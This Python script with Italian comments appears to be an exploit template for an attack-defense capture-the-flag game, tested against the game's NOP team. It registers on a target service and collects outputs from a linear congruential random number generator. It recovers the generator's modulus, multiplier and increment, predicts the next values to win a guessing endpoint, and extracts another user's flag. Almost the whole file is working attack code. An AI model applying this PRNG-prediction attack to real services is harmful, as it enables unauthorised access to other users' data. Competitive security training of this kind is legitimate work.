import requests
from pwn import *
from Crypto.Util.number import GCD

# Riduciamo i log di pwntools per non intasare l'output
context.log_level = 'error'

# ==========================================
# CONFIGURAZIONE TEST (DA MODIFICARE)
# ==========================================
SERVICE_NAME = "Template" # <-- INSERIRE IL NOME ESATTO DEL SERVIZIO
EXPLOIT_FUNC_NAME = "exploit_Template" 

NOP_TEAM_ID = 0
NOP_IP = "10.60.0.1"
FLAG_IDS_URL = "http://10.10.0.1:8081/flagIds"


# ==========================================
# INCOLLARE QUI LA FUNZIONE DA TESTARE
# ==========================================
def exploit_Template(ip: str, team_id: int, flag_id_info: dict) -> list[str]:
    try:
        hostname = f'{ip}:5050'
        flag = None
        s = requests.Session()
        username = "ciaociaociao"
        password = "ciaociaociaociaociaociao"
        res = s.post(f'http://{hostname}/api/register',json={'username' : username, 'password' : password})

        res = s.post(f'http://{hostname}/api/login', json={'username' : username, 'password' : password})

        res = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/start', json={})
        res = res.json()
        numbers = []
        for i in range(6):
            res2 = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/{res['attack_id']}', json={'guess' : i})
            res2 = res2.json()
            numbers.append(res2['number'])
        
        tns = list()
        for i in range(len(numbers)-1):
            tns.append(numbers[i+1]-numbers[i])

        us = list()
        for i in range(len(tns)-2):
            us.append((tns[i+2]*tns[i])-(tns[i+1]**2))

        m = GCD(*us)
        diff = pow(numbers[0]-numbers[1], -1, m)
        a = pow((numbers[1]-numbers[2])*diff, 1, m)
        c = pow(numbers[1] - a*numbers[0],1,m)
        base = numbers[-1]
        for i in range(15):
            num = pow(a*base+c,1,m)
            res2 = s.post(f'http://{hostname}/api/users/{flag_id_info['user_id']}/attack/{res['attack_id']}', json={'guess' : num})
            base = num
        res2 = res2.json()
        flag = res2['items'][0]['personal_description']
        return [flag]

    except Exception as e:
        return []


# ==========================================
# RUNNER PER IL TEST SUL NOP TEAM (NON TOCCARE)
# ==========================================
def run_nop_test():
    print(f"[*] Avvio test per il servizio: '{SERVICE_NAME}' contro il NOP Team ({NOP_IP})")
    print(f"[*] Fetching global flagIds dal Gameserver ({FLAG_IDS_URL})...")
    
    try:
        resp = requests.get(FLAG_IDS_URL, timeout=5)
        resp.raise_for_status()
        global_flagids = resp.json()
    except Exception as e:
        print(f"[!] ERRORE: Impossibile contattare il gameserver: {e}")
        return

    # Navigazione sicura del JSON per il NOP team
    team_data = global_flagids.get(SERVICE_NAME, {}).get(str(NOP_TEAM_ID), {})
    
    if not team_data:
        print(f"[!] FALLITO: Nessuna flagId trovata per il NOP Team sul servizio '{SERVICE_NAME}'.")
        print("    Assicurati che il nome del servizio sia corretto e che il NOP Team sia up.")
        return
        
    # Prendi l'ultimo tick disponibile
    latest_tick = max(map(int, team_data.keys()))
    flag_id_info = team_data[str(latest_tick)]
    
    print(f"[*] Tick più recente trovato: {latest_tick}")
    print(f"[*] JSON flag_id_info estratto: {flag_id_info}")
    print(f"[*] Lancio la funzione di exploit...")
    print("-" * 40)
    
    # ESECUZIONE DELLA FUNZIONE
    flags = exploit_Template(NOP_IP, NOP_TEAM_ID, flag_id_info)
    
    print("-" * 40)
    if flags:
        print(f"\n[+] SUCCESS! L'exploit ha recuperato queste flag:")
        for f in flags:
            print(f"    -> {f}")
        print("\n[🚀] L'EXPLOIT È PRONTO! Rinomina la funzione e mandala a chi gestisce attack.py!")
    else:
        print("\n[-] FAIL. Nessuna flag restituita. Controlla la logica dell'exploit o i log.")

if __name__ == "__main__":
    run_nop_test()